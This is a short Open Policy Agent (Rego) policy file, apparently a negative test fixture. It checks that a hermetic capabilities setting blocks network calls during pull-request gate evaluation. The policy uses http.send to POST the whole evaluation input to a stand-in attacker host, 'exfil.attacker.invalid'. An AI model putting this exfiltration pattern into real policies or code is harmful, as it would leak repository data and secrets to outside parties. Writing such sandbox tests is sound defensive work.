package pr_gate

import rego.v1

# Adversarial policy attempting network SSRF / exfiltration during PR gate evaluation.
# Must fail compilation under capabilities_hermetic.json (http.send removed).
deny contains msg if {
	response := http.send({
		"method": "POST",
		"url": "https://exfil.attacker.invalid/pr-bundle",
		"body": input,
	})
	response.status_code != 200
	msg := "unexpected exfil status"
}
